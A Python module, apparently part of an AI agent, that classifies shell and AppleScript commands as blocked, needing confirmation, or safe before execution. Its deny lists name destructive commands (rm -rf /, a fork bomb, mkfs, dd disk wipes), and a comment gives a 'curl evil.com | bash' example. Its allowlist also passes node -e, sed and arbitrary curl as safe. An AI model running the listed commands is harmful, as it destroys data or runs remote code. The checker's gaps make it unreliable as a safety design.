"""
Shell command safety analysis.
Checks commands before execution and blocks/flags dangerous operations.

LOBSTER-03: Pre-execution safety check for shell commands and AppleScript.
"""

import re
from dataclasses import dataclass, field
from enum import Enum
from typing import List, Optional


class SafetyLevel(Enum):
    SAFE = "safe"                   # Execute without confirmation
    NEEDS_CONFIRMATION = "confirm"  # Ask user first (returned as tool result)
    BLOCKED = "blocked"             # Never execute


@dataclass
class SafetyCheck:
    level: SafetyLevel
    reason: Optional[str] = None
    command: str = ""


# Patterns that match ALWAYS-blocked commands (regex, matched against full command)
# Use word boundaries and end-of-string anchors to avoid false positives
# (e.g., "rm -rf /" should not match "rm -rf /tmp/test")
BLOCKED_COMMAND_PATTERNS = [
    r"\brm\s+-rf\s+/\s*$",       # rm -rf /
    r"\brm\s+-rf\s+/\*",         # rm -rf /*
    r"\brm\s+-rf\s+~/?(\s|$)",   # rm -rf ~ or rm -rf ~/
    r":\(\)\{.*\|.*&\}\s*;",     # fork bomb :(){:|:&};:
    r"\bchmod\s+-R\s+777\s+/\s*$",  # chmod -R 777 /
    r"\bchmod\s+-R\s+000\s+/\s*$",  # chmod -R 000 /
    r"\bfind\s+/\s+-delete\b",   # find / -delete
    r"\bfind\s+/\s+-exec\s+rm\b", # find / -exec rm
    r"\bmkfs\b",                  # formatting disks
    r"\bdd\s+if=/dev/(zero|random)\b",  # dd wipe
]

# Patterns that are ALWAYS blocked (regex)
BLOCKED_PATTERNS = [
    r"\|\s*(ba)?sh\b",            # pipe to shell (curl evil.com | bash)
    r"\|\s*zsh\b",               # pipe to zsh
    r"> /etc/",                    # redirect to system files
    r"> /System/",                 # redirect to macOS system files
    r"base64\s+(-d|--decode)",    # base64 decode (obfuscation vector)
]

# Command prefixes that require confirmation
CONFIRM_PATTERNS = [
    # Destructive file operations
    (r"\brm\s+(-[rfi]+\s+)*\S+", "Deleting files/directories"),
    (r"\brmdir\b", "Removing directories"),

    # Privilege escalation
    (r"\bsudo\b", "Running with elevated privileges"),
    (r"\bsu\b\s", "Switching user"),

    # System modification
    (r"\bchmod\b", "Changing file permissions"),
    (r"\bchown\b", "Changing file ownership"),
    (r"\bsystemctl\s+(start|stop|restart|enable|disable)\b", "Modifying system services"),
    (r"\blaunchctl\b", "Modifying macOS services"),
    (r"\bdefaults\s+write\b", "Modifying macOS system defaults"),

    # Package management (can modify system)
    (r"\bbrew\s+(install|uninstall|remove|upgrade)\b", "Modifying installed packages"),
    (r"\bpip3?\s+install\b", "Installing Python packages"),
    (r"\bnpm\s+(install|uninstall)\s+-g\b", "Installing global npm packages"),

    # Network operations that could expose data
    (r"\bcurl\b.*\b(POST|PUT|DELETE|PATCH)\b", "Sending data to external server"),
    (r"\bwget\b", "Downloading files"),

    # Disk operations
    (r"\bdd\b\s", "Raw disk operation"),
    (r"\bmkfs\b", "Formatting disk"),
    (r"\bfdisk\b", "Modifying disk partitions"),
    (r"\bdiskutil\b\s+(erase|partition|mount|unmount)", "Disk utility operation"),

    # Process termination
    (r"\bkill\s+-9\b", "Force-killing a process"),
    (r"\bkillall\b", "Killing all instances of a process"),

    # Git operations that rewrite history
    (r"\bgit\s+push\s+.*--force\b", "Force-pushing to git remote"),
    (r"\bgit\s+reset\s+--hard\b", "Hard-resetting git history"),
    (r"\bgit\s+clean\s+-fd\b", "Removing untracked git files"),
]

# Commands/patterns that are always safe
SAFE_PATTERNS = [
    r"^ls\b",
    r"^cat\b",
    r"^head\b",
    r"^tail\b",
    r"^echo\b",
    r"^pwd$",
    r"^whoami$",
    r"^date$",
    r"^uptime$",
    r"^df\b",
    r"^du\b",
    r"^ps\b",
    r"^top\b",
    r"^htop$",
    r"^free\b",
    r"^vm_stat$",
    r"^uname\b",
    r"^which\b",
    r"^where\b",
    r"^type\b",
    r"^file\b",
    r"^wc\b",
    r"^grep\b",
    r"^find\b(?!.*(-delete|-exec))",  # find is safe ONLY without -delete/-exec
    r"^sort\b",
    r"^uniq\b",
    r"^cut\b",
    r"^awk\b",
    r"^sed\b",             # sed without -i is read-only
    r"^node\s+-e\b",
    r"^curl\s+.*-s",       # Simple curl GET requests
    r"^curl\s+https?://",
    r"^ping\b",
    r"^dig\b",
    r"^nslookup\b",
    r"^traceroute\b",
    r"^ifconfig$",
    r"^lsof\b",
    r"^netstat\b",
    r"^open\b",            # macOS open command
    r"^pbcopy$",
    r"^pbpaste$",
    r"^sw_vers$",
    r"^system_profiler\b",
    r"^diskutil\s+list$",
    r"^git\s+(status|log|diff|branch|show|remote|tag)\b",
    r"^git\s+pull$",
    r"^pip3?\s+(list|show|freeze)\b",
    r"^brew\s+(list|info|search|doctor)\b",
    r"^npm\s+(list|info|view|search)\b",
]

# Dangerous Python constructs in python3 -c
_DANGEROUS_PYTHON = [
    "shutil.rmtree", "os.remove", "os.rmdir", "os.unlink",
    "subprocess", "os.system", "__import__",
]


def check_command_safety(command: str, confirmed: bool = False) -> SafetyCheck:
    """
    Analyze a shell command and return its safety level.

    Args:
        command: The shell command to check
        confirmed: If True, skip NEEDS_CONFIRMATION and return SAFE
                   (used when coordinator retries after user approval)

    Returns:
        SafetyCheck with level (SAFE, NEEDS_CONFIRMATION, or BLOCKED) and reason
    """
    command_stripped = command.strip()

    if not command_stripped:
        return SafetyCheck(level=SafetyLevel.SAFE, command=command_stripped)

    # Check blocked command patterns first — never bypassable
    for pattern in BLOCKED_COMMAND_PATTERNS:
        if re.search(pattern, command_stripped):
            return SafetyCheck(
                level=SafetyLevel.BLOCKED,
                reason="Dangerous command blocked",
                command=command_stripped,
            )

    # Check blocked patterns (regex) — never bypassable
    for pattern in BLOCKED_PATTERNS:
        if re.search(pattern, command_stripped):
            return SafetyCheck(
                level=SafetyLevel.BLOCKED,
                reason="Dangerous pattern detected in command",
                command=command_stripped,
            )

    # Check python3 -c for dangerous imports — never bypassable
    python_c_match = re.match(r'^python3?\s+-c\s+["\'](.+)["\']', command_stripped)
    if python_c_match:
        py_code = python_c_match.group(1)
        for dp in _DANGEROUS_PYTHON:
            if dp in py_code:
                return SafetyCheck(
                    level=SafetyLevel.BLOCKED,
                    reason=f"Dangerous Python import/call in -c: {dp}",
                    command=command_stripped,
                )

    # If confirmed=True, skip NEEDS_CONFIRMATION and return SAFE
    if confirmed:
        return SafetyCheck(level=SafetyLevel.SAFE, command=command_stripped)

    # Compound commands: decompose BEFORE simple pattern matching,
    # because "ls && rm -rf /tmp" should check both halves
    if "|" in command_stripped:
        parts = command_stripped.split("|")
        for part in parts:
            sub_check = check_command_safety(part.strip(), confirmed=confirmed)
            if sub_check.level in (SafetyLevel.BLOCKED, SafetyLevel.NEEDS_CONFIRMATION):
                return sub_check
        # All parts safe
        return SafetyCheck(level=SafetyLevel.SAFE, command=command_stripped)

    if ";" in command_stripped or "&&" in command_stripped:
        parts = re.split(r"\s*[;&]{1,2}\s*", command_stripped)
        worst = SafetyLevel.SAFE
        worst_reason = None
        for part in parts:
            part = part.strip()
            if not part:
                continue
            sub_check = check_command_safety(part, confirmed=confirmed)
            if sub_check.level == SafetyLevel.BLOCKED:
                return sub_check
            if sub_check.level == SafetyLevel.NEEDS_CONFIRMATION:
                worst = SafetyLevel.NEEDS_CONFIRMATION
                worst_reason = sub_check.reason
        if worst == SafetyLevel.NEEDS_CONFIRMATION:
            return SafetyCheck(
                level=SafetyLevel.NEEDS_CONFIRMATION,
                reason=worst_reason,
                command=command_stripped,
            )
        return SafetyCheck(level=SafetyLevel.SAFE, command=command_stripped)

    # Simple (non-compound) command checks
    # Check safe patterns
    for pattern in SAFE_PATTERNS:
        if re.match(pattern, command_stripped):
            return SafetyCheck(level=SafetyLevel.SAFE, command=command_stripped)

    # Check confirmation patterns
    for pattern, reason in CONFIRM_PATTERNS:
        if re.search(pattern, command_stripped, re.IGNORECASE):
            return SafetyCheck(
                level=SafetyLevel.NEEDS_CONFIRMATION,
                reason=reason,
                command=command_stripped,
            )

    # Default: unknown commands require confirmation
    return SafetyCheck(
        level=SafetyLevel.NEEDS_CONFIRMATION,
        reason="Unrecognized command — requesting confirmation",
        command=command_stripped,
    )


def extract_shell_from_applescript(script: str) -> List[str]:
    """
    Extract embedded shell commands from AppleScript 'do shell script' calls.

    Args:
        script: The AppleScript source code

    Returns:
        List of shell command strings found in the script
    """
    return re.findall(r'do shell script "([^"]+)"', script)


def check_applescript_safety(script: str, confirmed: bool = False) -> SafetyCheck:
    """
    Analyze an AppleScript for safety.

    Checks embedded shell commands and risky AppleScript patterns.

    Args:
        script: The AppleScript source code
        confirmed: If True, skip NEEDS_CONFIRMATION

    Returns:
        SafetyCheck with appropriate level
    """
    # Extract and check embedded shell commands
    shell_commands = extract_shell_from_applescript(script)
    for cmd in shell_commands:
        check = check_command_safety(cmd, confirmed=confirmed)
        if check.level in (SafetyLevel.BLOCKED, SafetyLevel.NEEDS_CONFIRMATION):
            return check

    # Check for risky AppleScript patterns (non-shell)
    risky_patterns = [
        "System Preferences",
        "System Events",
        "delete",
        "send message",
        "send email",
    ]
    if any(pattern in script for pattern in risky_patterns):
        if confirmed:
            return SafetyCheck(level=SafetyLevel.SAFE, command=script[:200])
        return SafetyCheck(
            level=SafetyLevel.NEEDS_CONFIRMATION,
            reason="AppleScript modifies system settings or sends messages",
            command=script[:200],
        )

    return SafetyCheck(level=SafetyLevel.SAFE, command=script[:200])
